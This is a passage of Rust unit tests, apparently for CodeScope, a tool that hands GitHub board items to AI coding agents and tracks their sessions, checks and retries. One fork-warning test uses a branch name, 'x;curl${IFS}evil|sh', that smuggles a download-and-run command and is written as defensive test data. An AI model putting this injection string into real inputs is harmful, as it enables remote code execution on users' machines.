        (PullRequestState::Open, true) if watch.marking_ready => CardNote::new(
            CardState::MarkingReady,
            format!("Marking PR #{number} ready for review…"),
            NoteTone::Working,
        ),
        (PullRequestState::Open, true) if kind == ItemKind::PullRequest => CardNote {
            state: CardState::DraftMovesOnceReady,
            text: format!("Draft PR #{number} · moves to In review once marked ready").into(),
            tone: NoteTone::Waiting,
            action: Some(CardAction::ReadyForReview),
        },
        (PullRequestState::Open, true) => CardNote {
            state: CardState::DraftTestByHand,
            text: format!("Draft PR #{number} · test by hand").into(),
            tone: NoteTone::NeedsYou,
            action: Some(CardAction::ReadyForReview),
        },
        (PullRequestState::Open, false) => {
            let open = CardState::PullRequestOpen;
            let (state, checks, tone) = match pr.checks {
                Checks::None => (open, "no checks", NoteTone::Waiting),
                Checks::Running => (open, "checks running", NoteTone::Waiting),
                Checks::Passing => (open, "checks passing", NoteTone::Waiting),
                Checks::Failing => (CardState::ChecksFailing, "checks failing", NoteTone::Failed),
            };
            CardNote::new(state, format!("PR #{number} · {checks}"), tone)
        }
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use codescope_core::agents::claude::title::TitleTurn;
    use codescope_core::board::findings::DecisionOption;

    #[test]
    fn a_choice_rings_once_per_move_and_says_what_to_choose() {
        let choice = |moved_at: &str| Choice {
            board_url: "https://github.com/users/octo/projects/1".into(),
            item_id: "PVTI_1".into(),
            number: Some(7),
            title: "Add dark mode".into(),
            hold: Hold::SeveralProjects("acme/web".into()),
            moved_at: moved_at.into(),
        };
        let on_a_board = HashSet::from(["PVTI_1".to_string()]);
        let mut rung = HashMap::new();

        let first = new_choices(&mut rung, vec![choice("t1")], &on_a_board);
        assert_eq!(first.len(), 1);
        let (title, detail) = choice_bell(&first[0]);
        assert_eq!(title, "#7 waits for you");
        assert_eq!(
            detail,
            "Add dark mode. Several projects have acme/web as a remote: pick the one that works \
             on it."
        );
        assert!(new_choices(&mut rung, vec![choice("t1")], &on_a_board).is_empty(), "next read");
        assert_eq!(new_choices(&mut rung, vec![choice("t2")], &on_a_board).len(), 1, "moved again");

        new_choices(&mut rung, Vec::new(), &HashSet::new());
        assert!(rung.is_empty(), "taken off the board");
    }

    #[test]
    fn a_drive_short_of_space_rings_once_until_no_start_waits_there() {
        let waits = |cards: &[(&str, u32)]| {
            let free = FreeSpace {
                bytes: 2_260_000_000,
                place: "D:".into(),
            };
            let mut wait = SpaceWait::new(&free);
            let board = "https://github.com/users/octo/projects/1";
            wait.cards = cards
                .iter()
                .map(|(id, number)| (board.to_string(), id.to_string(), Some(*number)))
                .collect();
            BTreeMap::from([("D:".to_string(), wait)])
        };
        let mut rung = HashSet::new();
        let none = HashSet::new();

        let first = new_space_waits(&mut rung, waits(&[("PVTI_1", 523), ("PVTI_2", 525)]), &none);
        assert_eq!(first.len(), 1);
        let (title, detail) = space_bell(&first[0], 5);
        assert_eq!(title, "Starts wait for space on D:");
        assert_eq!(detail, "2.1 GB free, 5 GB needed. #523 and #525 start once there is room.");
        let next = waits(&[("PVTI_1", 523), ("PVTI_2", 525), ("PVTI_3", 527)]);
        assert!(new_space_waits(&mut rung, next, &none).is_empty(), "the next read, same drive");
        let at_the_limit = BTreeMap::new();
        assert!(new_space_waits(&mut rung, at_the_limit, &none).is_empty());
        let later = waits(&[("PVTI_3", 527)]);
        assert!(new_space_waits(&mut rung, later, &none).is_empty(), "no start found room yet");

        let room = HashSet::from(["D:".to_string()]);
        assert!(new_space_waits(&mut rung, BTreeMap::new(), &room).is_empty(), "room again");
        let again = new_space_waits(&mut rung, waits(&[("PVTI_3", 527)]), &none);
        let (_, detail) = space_bell(&again[0], 5);
        assert_eq!(detail, "2.1 GB free, 5 GB needed. #527 starts once there is room.");
        let three = waits(&[("PVTI_1", 1), ("PVTI_2", 2), ("PVTI_3", 3)]);
        let (_, detail) = space_bell(&three["D:"], 8);
        assert_eq!(detail, "2.1 GB free, 8 GB needed. #1, #2 and #3 start once there is room.");
    }

    #[test]
    fn a_card_that_couldn_t_start_shows_one_line_and_offers_to_try_again() {
        let failure = StartFailure::new(
            "git worktree add --no-track -B x D:\\x base exited 128: Preparing worktree\n\
             fatal: cannot create directory at 'src': No space left on device",
        );
        let failed = FailedStart {
            trigger_at: "t1".into(),
            failure,
            retry: None,
        };
        let note = failed_note(&failed);
        let line = "Couldn't start: git worktree add: cannot create directory at 'src': No space \
                    left on device";
        assert_eq!(note.text.as_ref(), line);
        assert!(note.state == CardState::CouldntStart && note.tone == NoteTone::Failed);
        assert!(note.action == Some(CardAction::TryAgain));
        assert_eq!(CardAction::TryAgain.label(), "Try again");

        let at = Instant::now() + START_RETRY;
        let retrying = FailedStart {
            retry: Some((at, "14:32".into())),
            ..failed
        };
        assert_eq!(failed_note(&retrying).text.as_ref(), format!("{line} · tries again at 14:32"));
        assert!(!retrying.retry_due(Instant::now()) && retrying.retry_due(at));
    }

    #[test]
    fn board_log_gets_the_whole_message_of_a_start_that_failed() {
        let full = "git worktree add --no-track -B x D:\\x base exited 128: Preparing worktree\n\
                    fatal: cannot create directory at 'src': No space left on device";
        let failed = FailedStart {
            trigger_at: "t1".into(),
            failure: StartFailure::new(full),
            retry: None,
        };
        assert_eq!(failed.logged(), full);
        let retrying = FailedStart {
            retry: Some((Instant::now(), "14:32".into())),
            ..failed
        };
        assert_eq!(retrying.logged(), format!("{full} · tries again at 14:32"));
        let start = StartOf {
            board_url: "https://github.com/users/me/projects/2".into(),
            item_id: "PVTI_1".into(),
            number: 605,
            round: Round::Implementation,
            trigger_at: "t1".into(),
        };
        assert_eq!(start.failed(), "Couldn't start implementation on #605");
    }

    #[test]
    fn a_start_that_may_pass_tries_again_three_times_a_move() {
        let offline = StartFailure::transient("git fetch: unable to access");
        let tries: Vec<_> = (0..=START_RETRIES).map(|tries| retry_after(&offline, tries)).collect();
        assert_eq!(tries, [Some(START_RETRY), Some(START_RETRY), Some(START_RETRY), None]);
        assert_eq!(retry_after(&StartFailure::new("D:\\x already exists"), 0), None);
    }

    fn tab(running: Option<&[u32]>, idle: Option<bool>, typed: bool) -> TabAtHandover {
        tab_at_handover(&TabProbe {
            restarting: false,
            launched_lately: false,
            shell_gone: false,
            running,
            idle,
            stopped: false,
            typed,
        })
    }

    #[test]
    fn the_remotes_are_read_while_a_dispatch_waits_with_no_item_in_a_trigger_column() {
        let dir = tempfile::tempdir().unwrap();
        let git = |args: &[&str]| {
            std::process::Command::new("git").args(args).current_dir(dir.path()).output()
        };
        if git(&["init", "-q"]).is_err() {
            return;
        }
        git(&["remote", "add", "origin", "https://github.com/acme/app.git"]).unwrap();
        let path = dir.path().to_string_lossy().to_string();
        let input = |dispatched| ReadInput {
            boards: Vec::new(),
            viewers: HashMap::from([(
                Host::GitHub,
                Viewer {
                    login: "ana".to_string(),
                    id: "U_1".to_string(),
                },
            )]),
            known_access: HashMap::new(),
            projects: Some(vec![("p1".to_string(), path.clone())]),
            discussions: Vec::new(),
            workflows_due: Vec::new(),
            dispatched,
        };
        assert!(read_boards(input(false)).remotes.is_none(), "nothing to start or clean up");
        let remotes = read_boards(input(true)).remotes.expect("the cleanup needs them");
        assert_eq!(remotes.len(), 1);
        assert_eq!(remotes[0].project_id, "p1");
        let origin = ("origin".to_string(), "https://github.com/acme/app.git".to_string());
        assert_eq!(remotes[0].remotes, vec![origin]);
    }

    #[test]
    fn a_bare_shell_is_no_session_and_only_an_idle_claude_code_gets_the_task_typed() {
        use TabAtHandover::*;
        assert_eq!(tab(Some(&[]), None, false), Shell);
        assert_eq!(tab(Some(&[7]), Some(true), false), Idle);
        assert_eq!(tab(Some(&[7]), Some(true), true), Draft);
        assert_eq!(tab(Some(&[7]), Some(false), false), Busy);
        assert_eq!(tab(Some(&[7]), None, false), Other, "another agent, or any other program");
        assert_eq!(tab(None, None, false), Other, "nothing known about its processes");
        let stopped = TabProbe {
            restarting: false,
            launched_lately: false,
            shell_gone: false,
            running: Some(&[7]),
            idle: Some(true),
            stopped: true,
            typed: true,
        };
        assert_eq!(tab_at_handover(&stopped), Stopped, "Ctrl+Z hands its keys to the shell");
        for idle in [Some(false), None] {
            let other_status = TabProbe {
                idle,
                ..stopped
            };
            assert_eq!(tab_at_handover(&other_status), Stopped, "mid-turn or without a status");
        }
    }

    #[test]
    fn a_tab_a_claude_update_restarts_is_busy_whatever_runs_in_it() {
        for running in [None, Some(&[][..]), Some(&[7][..])] {
            let probe = TabProbe {
                restarting: true,
                launched_lately: false,
                shell_gone: false,
                running,
                idle: running.map(|_| true),
                stopped: false,
                typed: false,
            };
            assert_eq!(tab_at_handover(&probe), TabAtHandover::Busy);
        }
    }

    fn point(id: &str) -> DecisionPoint {
        DecisionPoint {
            id: id.into(),
            question: "Q?".into(),
            context: String::new(),
            options: ['A', 'B']
                .map(|letter| DecisionOption {
                    letter,
                    text: "x".into(),
                })
                .to_vec(),
            advice: 'A',
        }
    }

    fn answer(author: &str, choices: &[(&str, char)]) -> Answer {
        Answer {
            author: author.into(),
            created_at: "t".into(),
            url: "u".into(),
            choices: choices.iter().map(|(id, l)| (id.to_string(), *l)).collect(),
            body: String::new(),
        }
    }

    #[test]
    fn a_write_access_answer_no_read_could_recheck_stops_counting() {
        let at = Instant::now();
        let answer = (true, at);
        assert_eq!(usable_access(Some(&answer), at + ACCESS_RECHECK_AFTER), Some(true));
        assert_eq!(usable_access(Some(&answer), at + ACCESS_EXPIRES_AFTER), None);
        assert_eq!(usable_access(None, at), None);
    }

    #[test]
    fn a_tab_that_launched_lately_is_busy_until_its_program_shows() {
        use TabAtHandover::*;
        let lately = |running: Option<&[u32]>, idle: Option<bool>| {
            tab_at_handover(&TabProbe {
                restarting: false,
                launched_lately: true,
                shell_gone: false,
                running,
                idle,
                stopped: false,
                typed: false,
            })
        };
        assert_eq!(lately(Some(&[]), None), Busy, "its shell hasn't started the agent yet");
        assert_eq!(lately(Some(&[7]), None), Busy, "the agent hasn't written its session yet");
        assert_eq!(lately(None, None), Busy);
        assert_eq!(lately(Some(&[7]), Some(true)), Idle);
    }

    #[test]
    fn a_shell_that_exited_runs_only_its_orphans_and_an_unread_table_tells_nothing() {
        let table = [(1, 0), (10, 1), (11, 10), (12, 11)];
        assert_eq!(running_under(Some(10), &table), Some(vec![11, 12]));
        assert_eq!(running_under(Some(12), &table), Some(vec![]));
        assert_eq!(running_under(Some(40), &table), Some(vec![]), "its shell exited");
        let orphaned = [(1, 0), (41, 40), (42, 41)];
        assert_eq!(running_under(Some(40), &orphaned), Some(vec![41, 42]), "Windows keeps ppid");
        assert_eq!(running_under(None, &table), None);
        assert_eq!(running_under(Some(10), &[]), None);
        assert!(shell_gone(Some(40), &orphaned));
        assert!(!shell_gone(Some(10), &table));
        assert!(!shell_gone(None, &table));
        assert!(!shell_gone(Some(10), &[]), "an unread table tells nothing");
    }

    #[test]
    fn a_tab_whose_shell_is_gone_takes_no_typing() {
        use TabAtHandover::*;
        let gone = |running: Option<&[u32]>, idle: Option<bool>| {
            tab_at_handover(&TabProbe {
                restarting: false,
                launched_lately: false,
                shell_gone: true,
                running,
                idle,
                stopped: false,
                typed: false,
            })
        };
        assert_eq!(gone(Some(&[41]), Some(true)), Other, "its terminal no longer takes input");
        assert_eq!(gone(Some(&[41]), Some(false)), Other);
        assert_eq!(gone(Some(&[]), None), Shell);
    }

    #[test]
    fn a_turn_counts_as_running_only_while_its_transcript_says_so() {
        use codescope_core::SessionState::*;
        assert_eq!(turn_of(Idle, false), Turn::Ended);
        assert_eq!(turn_of(Busy, false), Turn::Running);
        assert_eq!(turn_of(PendingToolUse, false), Turn::Running);
        assert_eq!(turn_of(Unknown, false), Turn::Unknown);
        assert_eq!(turn_of(Idle, true), Turn::Quiet, "a guess at its end, or a killed agent");
    }

    #[test]
    fn findings_wait_for_every_session_on_the_worktree_and_only_claude_code_is_reminded() {
        use FindingsGate::{Held, Settled, Wait};
        use RemindBy::{Notice, Typing};
        use TabAtHandover::*;
        use Turn::{Ended, Quiet, Running, Unknown};
        assert_eq!(findings_gate(&[]), Settled(Notice), "with no session left, the user is told");
        assert_eq!(findings_gate(&[(Shell, Unknown), (Idle, Ended)]), Settled(Typing(1)));
        assert_eq!(
            findings_gate(&[(Idle, Ended), (Busy, Running)]),
            Wait,
            "another session there still works"
        );
        assert_eq!(
            findings_gate(&[(Draft, Ended)]),
            Settled(Notice),
            "the findings can be posted; problems go to the user, not into the tab"
        );
        assert_eq!(
            findings_gate(&[(Stopped, Ended), (Idle, Ended)]),
            Held(HeldBy::StoppedSession),
            "a stopped session may be mid-turn, and only the user can resume it"
        );
        assert_eq!(findings_gate(&[(Draft, Ended), (Idle, Ended)]), Settled(Typing(1)));
        assert_eq!(
            findings_gate(&[(Other, Running), (Shell, Unknown)]),
            Wait,
            "another agent still in its turn"
        );
        assert_eq!(
            findings_gate(&[(Other, Unknown), (Shell, Unknown)]),
            Held(HeldBy::Program),
            "a program that is no agent only the user can stop"
        );
        assert_eq!(
            findings_gate(&[(Other, Quiet), (Shell, Unknown)]),
            Held(HeldBy::QuietAgent),
            "an agent whose transcript went quiet may or may not be done"
        );
        assert_eq!(findings_gate(&[(Other, Unknown), (Busy, Running)]), Wait);
        assert_eq!(
            findings_gate(&[(Other, Ended)]),
            Settled(Notice),
            "another agent whose turn ended is done; the user is told, nothing is typed"
        );
    }

    #[test]
    fn the_task_waits_while_a_session_there_is_busy_or_unknown() {
        use TabAtHandover::*;
        let fresh = |tabs: &[TabAtHandover]| handover_to(tabs, Recorded::Fresh);
        assert_eq!(fresh(&[]), Handover::NewTab);
        assert_eq!(fresh(&[Shell, Shell]), Handover::NewTab);
        assert_eq!(fresh(&[Busy, Idle]), Handover::Type(1));
        assert_eq!(fresh(&[Shell, Busy]), Handover::Wait(Hold::SessionBusy));
        assert_eq!(fresh(&[Other, Shell]), Handover::Wait(Hold::OtherProgram));
        assert_eq!(fresh(&[Other, Busy]), Handover::Wait(Hold::SessionBusy));
        assert_eq!(fresh(&[Other, Draft]), Handover::Wait(Hold::UnsentInput));
        assert_eq!(fresh(&[Draft, Busy]), Handover::Wait(Hold::SessionBusy));
        assert_eq!(fresh(&[Stopped, Shell]), Handover::Wait(Hold::SessionStopped));
        assert_eq!(fresh(&[Stopped, Draft]), Handover::Wait(Hold::SessionStopped));
        assert_eq!(fresh(&[Stopped, Idle]), Handover::Type(1));
        assert_eq!(fresh(&[Stopped, Busy]), Handover::Wait(Hold::SessionBusy));
    }

    #[test]
    fn claude_code_and_codex_get_the_task_typed_only_while_they_wait_for_a_prompt() {
        use TabAtHandover::*;
        let claude = |status: Option<bool>| [tab(Some(&[7]), status, false)];
        let codex = |turn: Turn| [tab(Some(&[7]), idle_after(turn), false)];
        let to = |tabs: [TabAtHandover; 1]| handover_to(&tabs, Recorded::Fresh);
        assert_eq!(to(claude(Some(true))), Handover::Type(0));
        assert_eq!(to(codex(Turn::Ended)), Handover::Type(0));
        assert_eq!(to(claude(Some(false))), Handover::Wait(Hold::SessionBusy));
        assert_eq!(to(codex(Turn::Running)), Handover::Wait(Hold::SessionBusy));
        assert_eq!(to(codex(Turn::Quiet)), Handover::Wait(Hold::OtherProgram), "approval or hung");
        assert_eq!(to(codex(Turn::Unknown)), Handover::Wait(Hold::OtherProgram));
        assert_eq!(to(claude(None)), Handover::Wait(Hold::OtherProgram), "any other CLI");
        assert_eq!(tab(Some(&[7]), idle_after(Turn::Ended), true), Draft, "typed into Codex");
    }

    #[test]
    fn codex_waits_for_a_prompt_once_its_turn_ended_and_works_while_it_runs() {
        assert_eq!(idle_after(Turn::Ended), Some(true));
        assert_eq!(idle_after(Turn::Running), Some(false));
        assert_eq!(idle_after(Turn::Quiet), None, "it may wait on an approval, or hang");
        assert_eq!(idle_after(Turn::Unknown), None);
    }

    #[test]
    fn a_codex_tab_is_known_by_the_codex_process_under_its_shell() {
        let names: ProcessNames = [(11, "node.exe"), (12, "codex.exe"), (13, "git.exe")]
            .into_iter()
            .map(|(pid, name)| (pid, name.to_string()))
            .collect();
        assert_eq!(codex_in(&[11, 12], &names), Some(12));
        assert_eq!(codex_in(&[11, 13], &names), None, "codex quit and the shell runs git");
        assert_eq!(codex_in(&[14], &names), None, "a process the table has no name for");
    }

    #[test]
    fn a_recorded_session_resumes_in_its_tab_or_reopens_once_nothing_takes_the_task() {
        use TabAtHandover::*;
        let open = |index| Recorded::Open { index, typed: false };
        assert_eq!(handover_to(&[], Recorded::Closed), Handover::Reopen);
        assert_eq!(handover_to(&[Shell], Recorded::Closed), Handover::Reopen, "a plain terminal");
        assert_eq!(handover_to(&[Shell, Shell], open(1)), Handover::ResumeIn(1));
        let typed = Recorded::Open { index: 0, typed: true };
        assert_eq!(handover_to(&[Shell], typed), Handover::Wait(Hold::UnsentInput));
        assert_eq!(handover_to(&[Idle, Shell], open(1)), Handover::Type(0), "a waiting agent");
        assert_eq!(handover_to(&[Busy, Shell], open(1)), Handover::Wait(Hold::SessionBusy));
        assert_eq!(handover_to(&[Other], Recorded::Closed), Handover::Wait(Hold::OtherProgram));
        assert_eq!(handover_to(&[Stopped], Recorded::Closed), Handover::Wait(Hold::SessionStopped));
    }

    #[test]
    fn the_recorded_session_is_open_closed_or_not_to_be_resumed() {
        assert_eq!(recorded_at(None, &[("r1", false)]), Recorded::Fresh, "nothing recorded");
        let tabs = [("r0", false), ("r1", true)];
        let open = Recorded::Open {
            index: 1,
            typed: true,
        };
        assert_eq!(recorded_at(Some(("r1", false)), &tabs), open);
        assert_eq!(recorded_at(Some(("r9", true)), &tabs), Recorded::Closed);
        assert_eq!(recorded_at(Some(("r9", false)), &tabs), Recorded::Fresh, "live elsewhere");
    }

    fn row(agent: &str, agent_session: Option<&str>, closed: bool) -> Session {
        Session {
            id: "row-1".into(),
            worktree_path: "D:/wt".into(),
            branch: None,
            agent_id: Some(agent.into()),
            display_name: None,
            worktree_id: None,
            last_opened: None,
            agent_session_id: agent_session.map(Into::into),
            closed_at: closed.then(|| "2026-11-29T10:00:00Z".into()),
            title: None,
            item: None,
        }
    }

    fn built_in(id: &str) -> AgentProfile {
        codescope_core::built_in_defaults().into_iter().find(|p| p.id == id).unwrap()
    }

    #[test]
    fn claude_code_and_codex_sessions_resume_when_their_transcript_is_there() {
        let found = |_: &AgentProfile, _: &str, _: &str| true;
        for (cli, line) in [("claude", "claude --resume abc-1"), ("codex", "codex resume abc-1")] {
            let resume = resume_of(row(cli, Some("abc-1"), true), &built_in(cli), found);
            let resume = resume.expect(cli);
            let got = (resume.row.as_str(), resume.line.as_str(), resume.closed);
            assert_eq!(got, ("row-1", line, true), "{cli}");
        }
        for cli in ["gemini", "copilot", "pi", "opencode"] {
            let resume = resume_of(row(cli, Some("abc-1"), true), &built_in(cli), found);
            assert!(resume.is_none(), "{cli} keeps starting fresh");
        }
    }

    #[test]
    fn a_session_starts_fresh_when_it_can_not_be_resumed() {
        let claude = built_in("claude");
        let found = |_: &AgentProfile, _: &str, _: &str| true;
        let other_cli = resume_of(row("codex", Some("abc-1"), true), &claude, found);
        assert!(other_cli.is_none(), "the round runs another CLI");
        let unnamed = resume_of(row("claude", None, true), &claude, found);
        assert!(unnamed.is_none(), "its agent never named its session");
        let missing = |_: &AgentProfile, _: &str, _: &str| false;
        let gone = resume_of(row("claude", Some("abc-1"), true), &claude, missing);
        assert!(gone.is_none(), "nothing on disk to resume");
        let looked_up = |profile: &AgentProfile, folder: &str, id: &str| {
            (profile.id.as_str(), folder, id) == ("claude", "D:/wt", "abc-1")
        };
        let live = resume_of(row("claude", Some("abc-1"), false), &claude, looked_up);
        assert!(live.is_some_and(|resume| !resume.closed));
    }

    #[test]
    fn unanswered_points_offer_the_decide_button() {
        let discussion = Discussion {
            points: vec![point("B1"), point("B2")],
            answers: Vec::new(),
        };
        let note = decision_note(Some(&discussion), Some("maui1911"), false, ItemKind::Issue);
        assert_eq!(note.text.as_ref(), "2 decision points · decide here or on the issue");
        assert!(note.action == Some(CardAction::Decide));
        let unknown = decision_note(None, Some("maui1911"), false, ItemKind::Issue);
        assert_eq!(unknown.text.as_ref(), "Decision points posted · answer on the issue");
        assert!(unknown.action.is_none());
    }

    #[test]
    fn an_answer_names_who_gave_it_and_what_was_chosen() {
        let mut discussion = Discussion {
            points: vec![point("B1"), point("B2")],
            answers: vec![answer("Maui1911", &[("B1", 'B'), ("B2", 'A')])],
        };
        let mine = decision_note(Some(&discussion), Some("maui1911"), false, ItemKind::Issue);
        assert_eq!(mine.text.as_ref(), "Answered by you: B1 B, B2 A · move it to Ready");
        assert!(mine.action.is_none());
        let readied = decision_note(Some(&discussion), Some("maui1911"), true, ItemKind::Issue);
        assert_eq!(readied.text.as_ref(), "Answered by you: B1 B, B2 A · implementation starts");
        discussion.answers.push(answer("sanne", &[]));
        let theirs = decision_note(Some(&discussion), Some("maui1911"), false, ItemKind::Issue);
        assert_eq!(theirs.text.as_ref(), "Answered by @sanne: B1 B, B2 A · move it to Ready");
    }

    #[test]
    fn a_repair_s_card_says_what_it_repairs_and_when_it_needs_you() {
        let card = |note| {
            let card = repair_card(note);
            (card.text.to_string(), card.tone)
        };
        assert!(
            card(RepairNote::Running(FaultKind::Checks, 1))
                == ("Repairing failed checks · 1 of 2".into(), NoteTone::Working)
        );
        assert!(
            card(RepairNote::Running(FaultKind::Conflict, 2))
                == ("Resolving a conflict with its base · 2 of 2".into(), NoteTone::Working)
        );
        assert!(
            card(RepairNote::Running(FaultKind::Behind, 1))
                == ("Catching up with its base · 1 of 2".into(), NoteTone::Working)
        );
        assert!(
            card(RepairNote::Waits(FaultKind::Checks))
                == ("Checks failed · the repair waits for its session".into(), NoteTone::Waiting)
        );
        assert!(
            card(RepairNote::Stopped(FaultKind::Checks))
                == (
                    "The repair stopped without a push · see its session".into(),
                    NoteTone::NeedsYou
                )
        );
        assert!(
            card(RepairNote::GaveUp(FaultKind::Conflict))
                == (
                    "It conflicts with its base after 2 repairs · it needs you".into(),
                    NoteTone::NeedsYou
                )
        );
    }

    #[test]
    fn a_tab_of_another_agent_is_passed_over_once_nothing_works_there() {
        use TabAtHandover::{Busy, Draft, Idle, Other};
        let idle = (Idle, Turn::Ended, false);
        assert!(passed_over(Some("claude"), Some("copilot"), idle));
        assert!(passed_over(Some("claude"), Some("claude-opus"), idle), "same CLI");
        assert!(!passed_over(Some("copilot"), Some("copilot"), idle), "the round's own");
        assert!(!passed_over(None, Some("copilot"), idle), "a shell");
        assert!(!passed_over(Some("claude"), None, idle), "a round from before agents were kept");
        let busy = (Busy, Turn::Running, false);
        assert!(!passed_over(Some("claude"), Some("copilot"), busy), "still working");
        let draft = (Draft, Turn::Ended, true);
        assert!(!passed_over(Some("claude"), Some("copilot"), draft), "a prompt not sent");
        let unread = (Other, Turn::Unknown, false);
        assert!(!passed_over(Some("codex"), Some("claude"), unread), "can't tell");
        assert!(passed_over(Some("codex"), Some("claude"), (Other, Turn::Ended, false)));
    }

    #[test]
    fn a_handover_stopped_short_only_when_a_read_after_its_stop_saw_it_still_open() {
        let stop = Instant::now();
        let later = stop + Duration::from_secs(5);
        let follow = |worked, stopped_at| HandoverFollow {
            worked,
            stopped_at,
            ..HandoverFollow::default()
        };
        assert!(follow(true, None).session(true, true, Some(stop)) == HandoverSession::Busy);
        assert!(
            follow(true, Some(stop)).session(false, true, Some(later)) == HandoverSession::Stopped
        );
        assert!(
            follow(true, Some(later)).session(false, true, Some(stop)) == HandoverSession::Idle,
            "no read since it stopped"
        );
        assert!(
            follow(false, Some(stop)).session(false, true, Some(later)) == HandoverSession::Idle,
            "it hasn't worked on the handover yet"
        );
        assert!(
            follow(true, Some(stop)).session(false, false, Some(later)) == HandoverSession::Idle,
            "what was handed over is done"
        );
    }

    #[test]
    fn a_handover_is_worked_on_once_a_prompt_follows_it_or_this_run_did_not_start_it() {
        let at = "2026-11-27T10:00:00Z".to_string();
        let mut follow = HandoverFollow::default();
        follow.start(at.clone(), Some(3));
        follow.look(Some(at.clone()), false, Some(3));
        assert!(!follow.worked, "typed, not taken yet");
        assert!(follow.stopped_at.is_some());
        follow.look(Some(at.clone()), false, Some(4));
        assert!(follow.worked, "a prompt went by between two looks");
        follow.look(Some(at), true, Some(4));
        assert!(follow.stopped_at.is_none());
        let mut restarted = HandoverFollow::default();
        restarted.look(Some("2026-11-27T09:00:00Z".into()), false, Some(7));
        assert!(restarted.worked);
    }

    #[test]
    fn a_forwarded_comment_s_card_says_who_commented_and_where_it_stands() {
        let card = |note: ForwardNote| {
            let watch = PullRequestWatch {
                forward_note: Some(note),
                ..PullRequestWatch::default()
            };
            let card = forward_card(&watch).unwrap();
            (card.text.to_string(), card.tone)
        };
        let sanne = || vec!["sanne".to_string()];
        assert!(
            card(ForwardNote::Working(sanne()))
                == ("@sanne commented · handed to its session".into(), NoteTone::Working)
        );
        assert!(
            card(ForwardNote::Waits(vec!["sanne".into(), "piet".into()]))
                == ("@sanne and @piet commented · waits for its session".into(), NoteTone::Waiting)
        );
        assert!(
            card(ForwardNote::Stopped(vec!["a".into(), "b".into(), "c".into()]))
                == (
                    "@a, @b and @c commented · its session stopped without a push or a reply"
                        .into(),
                    NoteTone::NeedsYou
                )
        );
        assert!(card(ForwardNote::Posting) == ("Posting the reply…".into(), NoteTone::Working));
        let failed = PullRequestWatch {
            forward_note: Some(ForwardNote::Posting),
            forward_post_error: Some((Instant::now(), "HTTP 502".into())),
            ..PullRequestWatch::default()
        };
        let text = forward_card(&failed).unwrap().text;
        assert_eq!(text.as_ref(), "Couldn't post the reply: HTTP 502");
        let broken = PullRequestWatch {
            forward_note: Some(ForwardNote::FixReply),
            reply_reminder: Some(Reminder {
                problems: "a code block is not closed".into(),
                ..Reminder::default()
            }),
            ..PullRequestWatch::default()
        };
        let text = forward_card(&broken).unwrap().text;
        assert_eq!(text.as_ref(), "Reply incomplete: a code block is not closed");
    }

    #[test]
    fn a_waiting_comment_leaves_the_card_to_a_repair() {
        let waits = || Some(ForwardNote::Waits(vec!["sanne".into()]));
        let text = |watch: &PullRequestWatch| handover_card(watch).unwrap().text.to_string();
        let repairing = PullRequestWatch {
            forward_note: waits(),
            repair_note: Some(RepairNote::Running(FaultKind::Checks, 1)),
            ..PullRequestWatch::default()
        };
        assert_eq!(text(&repairing), "Repairing failed checks · 1 of 2");
        let waiting = PullRequestWatch {
            forward_note: waits(),
            ..PullRequestWatch::default()
        };
        assert_eq!(text(&waiting), "@sanne commented · waits for its session");
        let handed = PullRequestWatch {
            forward_note: Some(ForwardNote::Working(vec!["sanne".into()])),
            repair_note: Some(RepairNote::Stopped(FaultKind::Checks)),
            ..PullRequestWatch::default()
        };
        assert_eq!(text(&handed), "@sanne commented · handed to its session");
    }

    #[test]
    fn a_fork_s_card_offers_to_start_it() {
        let note = hold_note(&Hold::FromFork, false);
        assert!(note.tone == NoteTone::NeedsYou);
        assert!(note.action == Some(CardAction::StartFromFork));
        let other = hold_note(&Hold::NoMove, false);
        assert!(other.tone == NoteTone::Waiting && other.action.is_none());
    }

    #[test]
    fn a_card_held_for_who_moved_it_offers_start_and_still_only_waits() {
        let hold = Hold::MovedByOther("sanne".into());
        let note = hold_note(&hold, true);
        assert!(note.tone == NoteTone::Waiting);
        assert!(note.action == Some(CardAction::StartHeldMove));
        assert_eq!(note.text.as_ref(), "Moved by @sanne: move it yourself to start");
        assert_eq!(CardAction::StartHeldMove.label(), "Start");
        let not_offered = hold_note(&hold, false);
        assert!(not_offered.tone == NoteTone::Waiting && not_offered.action.is_none());
    }

    #[test]
    fn an_item_several_projects_could_take_asks_which() {
        let note = hold_note(&Hold::SeveralProjects("maui1911/CodeScope".into()), false);
        assert!(note.tone == NoteTone::NeedsYou);
        assert!(note.action == Some(CardAction::PickProject));
        let none = hold_note(&Hold::NoProject("maui1911/CodeScope".into()), false);
        assert!(none.tone == NoteTone::NeedsYou);
        assert!(none.action == Some(CardAction::CloneAndStart));
    }

    #[test]
    fn starting_a_fork_s_pull_request_warns_what_its_branch_can_do() {
        let head = PullRequestHead {
            branch: "main".into(),
            is_cross_repository: true,
            repository: Some("octo/CodeScope".into()),
            maintainer_can_modify: true,
        };
        let (title, message, detail) = fork_warning(421, &head);
        assert_eq!(title, "Start #421 from a fork?");
        assert!(message.starts_with("Its branch comes from octo/CodeScope."), "{message}");
        assert!(message.contains("CLAUDE.md"), "{message}");
        assert!(message.contains("can run commands on this computer"), "{message}");
        assert_eq!(
            detail,
            "Its author allows edits by maintainers, so the agent can push to main in \
             octo/CodeScope."
        );
        let closed = PullRequestHead {
            maintainer_can_modify: false,
            ..head.clone()
        };
        assert_eq!(
            fork_warning(421, &closed).2,
            "Its author doesn't allow edits by maintainers, so the round can only reply."
        );
        let gone = PullRequestHead {
            repository: None,
            ..head
        };
        let (_, message, detail) = fork_warning(421, &gone);
        assert!(message.starts_with("Its branch comes from a fork that is gone."), "{message}");
        assert_eq!(detail, "Its fork is gone, so the round can only reply.");
        let odd = PullRequestHead {
            branch: "x;curl${IFS}evil|sh".into(),
            ..closed
        };
        assert_eq!(
            fork_warning(421, &PullRequestHead { maintainer_can_modify: true, ..odd }).2,
            "Its branch name has characters CodeScope doesn't put in a command, so the round \
             can only reply."
        );
    }

    #[test]
    fn decision_points_on_a_pull_request_item_are_answered_there() {
        let item = ItemKind::PullRequest;
        let mut discussion = Discussion {
            points: vec![point("B1"), point("B2")],
            answers: Vec::new(),
        };
        let note = decision_note(Some(&discussion), Some("maui1911"), false, item);
        assert_eq!(note.text.as_ref(), "2 decision points · decide here or on the pull request");
        let unknown = decision_note(None, Some("maui1911"), false, item);
        assert_eq!(unknown.text.as_ref(), "Decision points posted · answer on the pull request");
        discussion.answers.push(answer("Maui1911", &[("B1", 'B')]));
        let readied = decision_note(Some(&discussion), Some("maui1911"), true, item);
